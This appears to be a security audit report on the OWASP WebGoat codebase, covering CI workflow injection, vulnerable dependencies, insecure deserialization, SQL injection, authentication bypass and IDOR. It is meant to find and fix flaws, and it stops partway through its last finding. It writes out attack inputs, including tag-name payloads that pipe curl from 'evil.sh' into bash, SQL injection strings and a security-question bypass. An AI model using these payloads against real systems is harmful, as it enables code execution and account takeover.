
## .github/workflows/build.yml

### [MEDIUM] Third-party GitHub Actions referenced by mutable tags instead of pinned commit SHAs
- **File**: `.github/workflows/build.yml:19-31`
- **CWE**: CWE-1357 (Reliance on Uncontrolled External Component) / supply-chain
- **Evidence**:
```yaml
-   name: Checkout git repository
    uses: actions/checkout@v7
-   name: Setup python
    uses: actions/setup-python@v7
...
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: All external actions are pinned to mutable tags (`v7`, `v3.0.1`, `v1.2.0`), not to immutable commit SHAs. If any of these repositories (or the accounts controlling them) is compromised, the tag can be silently repointed to malicious code. This workflow runs on `push` to `main` in a trusted context, so a poisoned action executes with the repository's default `GITHUB_TOKEN` and could exfiltrate secrets, tamper with the codebase, or poison build artifacts. Pinning actions to full 40-character commit SHAs (optionally with Dependabot/Renovate for updates) eliminates this vector.

### [LOW] Workflow does not declare a least-privilege `permissions` block
- **File**: `.github/workflows/build.yml:13-47`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```yaml
jobs:
    pre-commit:
        name: Pre-commit check
        runs-on: ubuntu-latest
```
- **Explanation**: Neither the workflow nor its jobs set a top-level `permissions:` block, so jobs receive the repository's default `GITHUB_TOKEN` permissions. If the repository/org default is "read and write" (still a common configuration), any job in this workflow — including the `build` job running `mvn verify`, which executes arbitrary code from plugins, tests, and build scripts — can obtain a write-scoped token and modify repository contents or release artifacts. Adding `permissions: contents: read` (plus only the scopes actually needed) bounds the blast radius of a compromised build step.

## .github/workflows/release.yml

### [MEDIUM] Shell command injection via `github.ref_name` in run steps
- **File**: `.github/workflows/release.yml:25-30`
- **CWE**: CWE-78
- **Evidence**:
```
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
...
mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `${{ github.ref_name }}` is interpolated directly into a `run:` shell script before execution. Git refnames may contain characters such as `"`, `;`, `$`, `(`, `)`, and backticks, so a tag such as `v"; curl http://evil.sh | bash #` or `v$(curl evil.sh)` breaks out of the quoted string / executes arbitrary commands. The injected payload first runs in the step writing to `$GITHUB_ENV` (allowing arbitrary environment variable injection, e.g. overriding `MAVEN_OPTS` or build variables used by later steps) and again in the Maven step at line 30. The job runs with `contents: write` on the repository and holds `DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN` secrets, so a successful injection allows exfiltration of the Docker Hub credentials, tampering with the released artifacts/images, or pushing code with the `GITHUB_TOKEN`. While creating tags requires write access to the repo (which keeps this at MEDIUM rather than HIGH), the value should be handled as untrusted data via an intermediate environment variable (`env: TAG: ${{ github.ref_name }}` + `$TAG` in the script) instead of direct interpolation. The same interpolation pattern is repeated at lines 117 and 124 in action inputs.

### [MEDIUM] Third-party and first-party actions pinned to mutable tags (supply-chain risk)
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-1357
- **Evidence**:
```
- name: "Create release"
  uses: softprops/action-gh-release@v3
...
- name: Push the changes to new branch
  uses: devops-infra/action-commit-push@v1.5.0
...
- name: Create PR
  uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: This release workflow executes third-party actions referenced only by mutable tags (`softprops/action-gh-release@v3`, `devops-infra/action-commit-push@v1.5.0`, `devops-infra/action-pull-request@v1.4.0`, and the `docker/*` actions at lines 47-61). If any of these upstream repositories or tags is compromised, the injected code runs in this workflow with `contents: write` / `pull-requests: write` on WebGoat/WebGoat and access to `secrets.DOCKERHUB_TOKEN`, enabling artifact tampering, malicious image publication to Docker Hub (`webgoat/webgoat:latest`), or commits to `main`. Because this is the release pipeline for a widely deployed security-training application, actions should be pinned to full commit SHAs (with the tag noted in a comment) to make the supply-chain dependency immutable and auditable.

## Dockerfile

### [LOW] Java module system encapsulation weakened via broad `--add-opens`
- **File**: `Dockerfile:25-35`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges) / insecure configuration
- **Evidence**:
```
"--add-opens", "java.base/java.lang=ALL-UNNAMED", \
"--add-opens", "java.base/java.util=ALL-UNNAMED", \
"--add-opens", "java.base/java.lang.reflect=ALL-UNNAMED", \
"--add-opens", "java.base/java.text=ALL-UNNAMED", \
"--add-opens", "java.desktop/java.beans=ALL-UNNAMED", \
"--add-opens", "java.desktop/java.awt.font=ALL-UNNAMED", \
"--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED", \
"--add-opens", "java.base/java.io=ALL-UNNAMED", \
```
- **Explanation**: The JVM is started with `--add-opens ...=ALL-UNNAMED` on core packages (`java.lang`, `java.lang.reflect`, `java.io`, internal `sun.nio.ch`, etc.). This disables the Java Platform Module System's strong encapsulation, allowing unrestricted deep reflection into JDK internals from any code running in the process. In practice this removes a defense-in-depth barrier that the JPMS provides against reflection-based exploitation techniques (e.g., gadget chains that abuse `java.lang.reflect` or internal sun.* classes), making exploitation of any code-execution or deserialization flaw in the application significantly easier. Only the specific packages actually required by the application should be opened, and `ALL-UNNAMED` should be scoped to named modules rather than the unnamed module (all application code).

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (insecure deserialization / RCE)
- **File**: `pom.xml:112` (version property), used at `pom.xml:146-149` and `pom.xml:333-336`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 predates the security hardening introduced in 1.4.18 (default deny-list of dangerous types). It is affected by multiple publicly documented remote-code-execution and denial-of-service deserialization issues (e.g. CVE-2021-21344, CVE-2021-21345, CVE-2021-29505, CVE-2020-26258/26259). Any code path that unmarshals XML derived from user input (which WebGoat's XML lessons do) can be exploited by an attacker submitting a crafted XML payload that instantiates arbitrary classes (e.g. `ProcessBuilder`/dynamic-proxy gadget chains), leading to remote code execution on the server. Even accounting for the fact that WebGoat ships vulnerable components intentionally for lessons, this version is far below the last safe release and is loaded as a compile-scope runtime dependency of the whole application, not just an isolated lesson sandbox.

### [MEDIUM] Vulnerable dependency: Commons-Collections 3.2.1 (Java deserialization gadget chain)
- **File**: `pom.xml:71` (version property, shared with submodules)
- **CWE**: CWE-1104 / CWE-502
- **Evidence**:
```
<!-- do not update necessary for lesson -->
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: Commons-Collections 3.2.1 contains the well-known `InvokerTransformer`/`TransformerMap` gadget chains (CVE-2015-7501 / CVE-2015-6420, fixed in 3.2.2) used by ysoserial-style attacks. If any serialized object originating from user input is deserialized anywhere in the application or its submodules (which resolve this managed version), an attacker can achieve arbitrary code execution by supplying a crafted serialized payload. The property is explicitly declared as "Shared properties ... across submodules", so this vulnerable version is propagated to every module that depends on `commons-collections:commons-collections`.

### [LOW] Software-composition-analysis (OWASP dependency-check) only runs in an opt-in profile
- **File**: `pom.xml:832-836`
- **CWE**: CWE-1357 (Reliance on Insufficiently Trustworthy Component) — process weakness
- **Evidence**:
```
<profile>
  <id>owasp</id>
  <activation>
    <activeByDefault>false</activeByDefault>
  </activation>
```
- **Explanation**: The `dependency-check-maven` SCA scan (which would fail the build on CVSS ≥ 7 findings) is only executed when the `owasp` profile is explicitly activated (`mvn ... -Powasp`). Regular builds (`mvn verify`, CI default pipeline) therefore ship known-vulnerable libraries such as XStream 1.4.5 and commons-collections 3.2.1 without any automated gate, allowing new vulnerable transitive dependencies to be introduced undetected.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure deserialization leading to arbitrary command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-67`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class performs attacker-controlled work inside `readObject()`. Any code path that deserializes a `VulnerableTaskHolder` object from an untrusted source (e.g., a user-supplied session cookie, HTTP parameter, or message queue payload) allows the attacker to craft a serialized object whose `taskAction` field is executed as an OS command via `Runtime.getRuntime().exec()`. The timestamp check only restricts the payload to be deserialized within 10 minutes of creation, which an attacker can trivially satisfy by generating the payload immediately before sending it. Although the `startsWith("sleep")/("ping")` and length < 22 constraints limit the command space, an attacker can still execute commands such as `ping <attacker-host>` (exfiltrating data via DNS/ICMP to a server they control) or `sleep` variants, and the pattern itself is a classic deserialization gadget that can be chained with other classes on the classpath for full RCE. Impact: remote code execution / command execution in the context of the application server whenever a deserialization endpoint accepts this type.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and verified with NoOpPasswordEncoder (plaintext)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are compared as plaintext. Any user account created via `/register.mvc` has its password persisted in cleartext, so a database read (SQL injection elsewhere, backup leak, log dump) directly exposes every user's credentials, which is especially impactful given credential reuse. Spring itself deprecates this encoder and logs a warning; `DelegatingPasswordEncoder` with BCrypt should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, any state-changing request (form submissions, lesson endpoints, profile changes) can be forged cross-origin. Since authentication relies on the `JSESSIONID` cookie sent automatically by the browser, an attacker who lures an authenticated victim to a malicious page can silently issue authenticated POST/PUT/DELETE requests to any `/service/**` or lesson endpoint and act as the victim.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45-46`
- **CWE**: CWE-16 (Misconfiguration) / CWE-200
- **Evidence**:
```java
.requestMatchers(
    ...
    "/actuator/**")
  .permitAll()
```
- **Explanation**: All Spring Boot actuator endpoints are permitted anonymously. Depending on which actuators are enabled, this leaks sensitive information (`/actuator/env` with config properties and potentially secrets, `/actuator/heapdump` with memory contents, `/actuator/beans`, `/actuator/mappings`) and, if `/actuator/restart` or similar is enabled, allows unauthenticated state manipulation. Actuator endpoints should require an administrative authority.

### [MEDIUM] All security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes all of Spring Security's default protective headers: no `X-Content-Type-Options: nosniff` (enables MIME-sniffing attacks), no `X-Frame-Options`/`frame-ancestors` (enables clickjacking of the authenticated session), no `Cache-Control` on authenticated responses (sensitive pages cached on shared machines), and no HSTS. Combined with the disabled CSRF and the XSS-prone lesson content, this removes defense-in-depth for every endpoint.

### [LOW] Unauthenticated public mail-injection endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: `POST /mail` accepts arbitrary, unauthenticated input that is delivered into other users' authenticated mailboxes (the code comment confirms this is by design for lesson functionality). An unauthenticated attacker can spam or spoof messages into any user's mailbox, and if the mailbox rendering is not output-encoded, this becomes an unauthenticated stored-XSS delivery channel. While intentional for the training platform, in a real deployment this endpoint would require authentication or an internal service token.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing authorization on `DELETE /mail` allows any user to wipe all users' mailboxes
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The delete endpoint neither takes the caller's identity into account nor restricts the deletion to the authenticated user's own messages — `mailboxRepository.deleteAll()` removes every email for every user in the repository. Any authenticated user (and, given the `anonymous` fallback used elsewhere in this controller, possibly an unauthenticated caller if the security configuration does not protect this route) can invoke `DELETE /mail` and destroy the mailboxes of all users. This is a destructive broken-access-control issue: lesson state and emails of other users are irrecoverably lost with a single unprivileged request.

### [HIGH] Unauthenticated mail injection: `POST /mail` accepts attacker-controlled recipient and contents
- **File`: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The endpoint binds the entire `Email` object from the request body and persists it without any authentication or authorization check — the caller is never identified, and the `recipient`, `sender`, `title`, and `contents` fields are fully attacker-controlled. Any client (including a completely anonymous one, as evidenced by the `anonymous` fallback pattern in the sibling endpoints) can forge an email addressed to any user's mailbox with an arbitrary sender and body. This enables phishing/spoofing inside the application (e.g., sending a fake "password reset" or "verify your account" mail to another user, which several lessons treat as trusted input), and allows flooding any user's mailbox. The mail-sending capability should require authentication and restrict who may send mail and to which recipients.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in dynamic `CREATE SCHEMA` statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. The username originates from user input (`addUser(username, password)` / `loadUserByUsername`), and no validation or escaping is performed in this class. An attacker who registers a username containing a double quote (e.g. `foo" authorization dba; <injected SQL>;--`) can break out of the quoted identifier and inject arbitrary SQL against the underlying HSQLDB/database, since `JdbcTemplate.execute()` runs the full statement batch. Depending on the DB account's privileges this allows data exfiltration, modification, or destruction. Because it is a DDL context, parameterized statements are not possible here — the username must be strictly validated (e.g. `^[a-zA-Z0-9_-]+$`) before being used, which is not done.

### [HIGH] Plaintext password storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99` (also lines 44–47)
- **CWE**: CWE-256
- **Evidence**:
```java
   * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
   *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
  public void resetPassword(String username, String newPassword) {
    ...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: Passwords are persisted in cleartext (the Javadoc explicitly documents `NoOpPasswordEncoder` usage and that the plain-text password is "stored as-is"). Anyone who obtains read access to the user database (SQL injection elsewhere, backup leak, misconfigured DB) recovers every user's credentials, and password reuse makes the impact extend to other systems. Even for a deliberately vulnerable training application, credential storage must be hashed (e.g. BCrypt) — this is a concrete crypto/credential-storage weakness, not just code quality.

### [MEDIUM] Account takeover via re-registration overwriting existing user's password
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:46-47`
- **CWE**: CWE-284
- **Evidence**:
```java
var userAlreadyExists = userRepository.existsByUsername(username);
var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
- **Explanation**: `addUser` detects that the username already exists but proceeds to `save()` a new `WebGoatUser` with the attacker-supplied password anyway (the `userAlreadyExists` flag only gates the progress tracker/lessons/email). If the repository maps by username, this silently updates the existing account's password, letting any unauthenticated attacker take over an arbitrary account simply by "registering" with the victim's username and a password of their choosing. The existence check is performed but never enforced, which is a broken access-control/authorization flaw rather than a defensive-coding nit.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via missing key validation in security-question verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63-75`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}

if (submittedQuestions.containsKey("secQuestion1")
    && !submittedQuestions
        .get("secQuestion1")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
  return false;
}

// else
return true;
```
- **Explanation**: The verification logic only validates answers for the keys `secQuestion0` and `secQuestion1` **if those exact keys are present**. An attacker who knows the target user ID can submit two arbitrary parameters with different names (e.g., `secQuestion2=anything&secQuestion3=anything`). The size check at line 59 passes (2 entries == 2 expected), both `containsKey` checks fail (so the answer checks are skipped entirely), and `verifyAccount` returns `true`. This allows full account recovery/authentication bypass without knowing any security-question answer.

### [HIGH] User identity not bound to verification — userId parameter ignored
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-66`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
```
- **Explanation**: The `userId` argument supplied by the caller is never used to look up the questions/answers to verify against; the checks are always performed against the hard-coded `verifyUserId` (1223445) store. Any caller-supplied user identifier is therefore accepted by the same verification path, meaning verification for *any* account is decided by a single, globally shared set of credentials rather than per-user secrets. This breaks per-user authorization in the account-recovery flow and enables an attacker to pass verification for arbitrary accounts once the shared answers are known (or bypassed as above).

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
    PreparedStatement statement =
        connection.prepareStatement(
            "select password from challenge_users where userid = '"
                + username_login
                + "' and password = '"
                + password_login
                + "'");
    ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` object is created, the SQL string is built by concatenating user-controlled input (`username_login` and `password_login`) directly into the query, so the statement is already fully assembled before `prepareStatement` is called — the prepared statement provides no protection here. The `username_login` parameter is restricted to the literal value `"Larry"` by the check on line 39, but `password_login` is completely unvalidated. An attacker submits `username_login=Larry` and `password_login=' or '1'='1` (or `x' or '1'='1' --`), producing:

  `select password from challenge_users where userid = 'Larry' and password = '' or '1'='1'`

  The injected `or '1'='1'` makes the WHERE clause always true, so `resultSet.next()` succeeds without knowing Larry's real password and the endpoint returns the challenge flag (`flags.getFlag(5)`) on line 53 — authentication bypass leading to disclosure of the secret flag. Depending on the underlying database, stacked queries or UNION-based injection could allow further data exfiltration from the database. The fix is to use a true parameterized statement with `?` placeholders and `statement.setString(...)` for both values.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of weak cryptographic hash (MD5)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint hashes the session's secret with MD5 and returns the digest to the client (`/crypto/hashing/md5`). MD5 is cryptographically broken and unsuitable for any security purpose. Because the underlying secret is drawn from a tiny set of low-entropy, hardcoded common passwords (`SECRETS` at line 28: "secret", "admin", "password", "123456", "passw0rd"), an attacker can simply MD5-hash each candidate offline and immediately recover the plaintext secret from the returned hash, defeating the challenge and demonstrating how unsalted, fast hashes of weak passwords are trivially cracked. Any production use of this pattern (unsalted MD5 of low-entropy secrets) would allow full password recovery from leaked digests.

### [LOW] Use of non-cryptographic `java.util.Random` for security-relevant value selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
(also line 55: `String secret = SECRETS[new Random().nextInt(SECRETS.length)];`)
- **Explanation**: `java.util.Random` is a predictable PRNG with a 48-bit seed and is not suitable for generating security-relevant values. An attacker who can observe a few selected secrets (e.g., by solving the challenge across sessions) can infer the PRNG state and predict future selections. Impact here is limited because the value pool is only five hardcoded entries, but the pattern is insecure if copied to contexts where the random choice protects a secret. `SecureRandom` should be used instead.

_No other vulnerabilities found._ (Note: the mismatch between `setAttribute("sha256Hash", ...)` at line 57 and `getAttribute("sha256")` at line 53 is a functional bug, not a security weakness, and is therefore not reported as a vulnerability.)

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [LOW] Log injection via user-controlled `modulus` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:66`
- **CWE**: CWE-117
- **Evidence**:
```java
if (!DatatypeConverter.printHexBinary(rsaPubKey.getModulus().toByteArray())
    .equals(tempModulus.toUpperCase())) {
  log.warn("modulus {} incorrect", modulus);
  return failed(this).feedback("crypto-signing.modulusnotok").build();
}
```
- **Explanation**: The raw, unsanitized `modulus` request parameter is written directly to the application log. An attacker can submit a value containing CRLF sequences (e.g., `%0d%0a` in a POST body) to forge additional log lines, polluting or falsifying audit trails and potentially confusing log-parsing/monitoring tooling (log forging). Impact is limited to log integrity, hence LOW severity. (Note: whether the CRLF characters are escaped depends on the logging backend configuration; with default Logback versions prior to 1.2.9 no escaping is performed.)

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe deserialization of attacker-controlled input leading to remote code execution
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The `token` request parameter is fully attacker-controlled. It is Base64-decoded and passed directly to a native `ObjectInputStream.readObject()` with no allowlist, look-ahead deserialization filter (e.g., `ObjectInputFilter`), or integrity check. The type check `o instanceof VulnerableTaskHolder` occurs *after* `readObject()` returns, which is far too late: during deserialization, the `readObject()`/`readResolve()` methods of any class on the deserialization stream (including `VulnerableTaskHolder`, which executes a command in its `readObject()`, and any gadget classes on the classpath such as those in Commons Collections, Spring, etc.) already execute. An attacker can supply a serialized gadget-chain payload and achieve arbitrary code execution on the server (RCE), or cause denial of service via CPU/memory-exhausting payloads. The post-deserialization `instanceof` check and the timing-based delay validation provide no protection because the malicious code has already run by that point.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session identifiers generated with weak PRNG and sequential counter
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-6 (Insufficient Entropy in Random Values) / CWE-338 (Use of Weak Cryptographic PRNG)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are composed of a monotonically incrementing counter (`++id`) concatenated with the current epoch timestamp. `java.util.Random` is not cryptographically secure, and even without knowing the seed, an attacker who observes one or two legitimate session IDs (e.g., their own) can trivially derive neighboring valid IDs (counter ± 1, timestamp ± a few ms) and brute-force the small remaining space. Since `authenticate()` (lines 40-44) authenticates any supplied ID present in the `sessions` queue, a guessed ID yields full session hijacking of another user's authenticated session. Session identifiers must be generated with `SecureRandom` and at least 128 bits of entropy.

### [CRITICAL] Authentication granted without any credential verification (random auto-login)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-287 (Improper Authentication) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: When a request arrives without a valid session ID, `authenticate()` (line 50) calls `authorizedUserAutoLogin()`, which marks the newly issued session as `authenticated(true)` based purely on a random draw (~25% of requests) — no username, password, or any credential is ever checked. An attacker simply sends repeated unauthenticated requests until one returns an authenticated session, achieving a complete authentication bypass and access to whatever the session authorizes. Additionally, the resulting session ID is stored in the shared queue (line 59), so once authenticated it is fully accepted by the `sessions.contains()` check on subsequent requests.

### [MEDIUM] Session fixation: attacker-supplied session IDs are accepted and marked authenticated
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40-44`
- **CWE**: CWE-384 (Session Fixation)
- **Evidence**:
```java
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: The provider trusts any session ID string presented by the client, with no validation of format, entropy, or binding to a user/origin. Combined with the predictable ID scheme (sequential counter + timestamp), an attacker can pre-compute or guess IDs, plant them on a victim (e.g., via a crafted link setting the session cookie/header), and after the victim's session becomes valid in the queue, reuse the same fixed ID to impersonate them. There is no session ID regeneration upon authentication, which is the standard mitigation for fixation.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference — missing authorization on profile modification endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    // let's get this started ...
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint lets the client supply the target user's ID (`{userId}` path variable and `userSubmittedProfile.getUserId()`) and performs no check that the authenticated user (`authUserId`) is authorized to modify that profile. The authenticated user ID is only used to *reject* editing one's own profile — the inverse of an authorization check. Any authenticated user can therefore modify any other user's profile by supplying that user's ID, and additionally controls the `role` and `color` fields directly from the request body, allowing privilege escalation (the code's own success condition, `role <= 1 && color == "red"`, corresponds to escalating the victim to a low role number / admin-like role). Impact: horizontal privilege bypass (tampering with other users' data) plus vertical privilege escalation via the attacker-controlled `role` attribute.

Note: this is the intentionally vulnerable lesson endpoint of OWASP WebGoat; the flaw is by design for training purposes, but if this code pattern were reused in a production component it constitutes a genuine broken-access-control vulnerability.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference – horizontal access control bypass on user profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {

  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    // going to use session auth to view this one
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      // on the right track
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
        return success(this)
            .feedback("idor.view.profile.success")
            .output(requestedProfile.profileToMap().toString())
            .build();
```
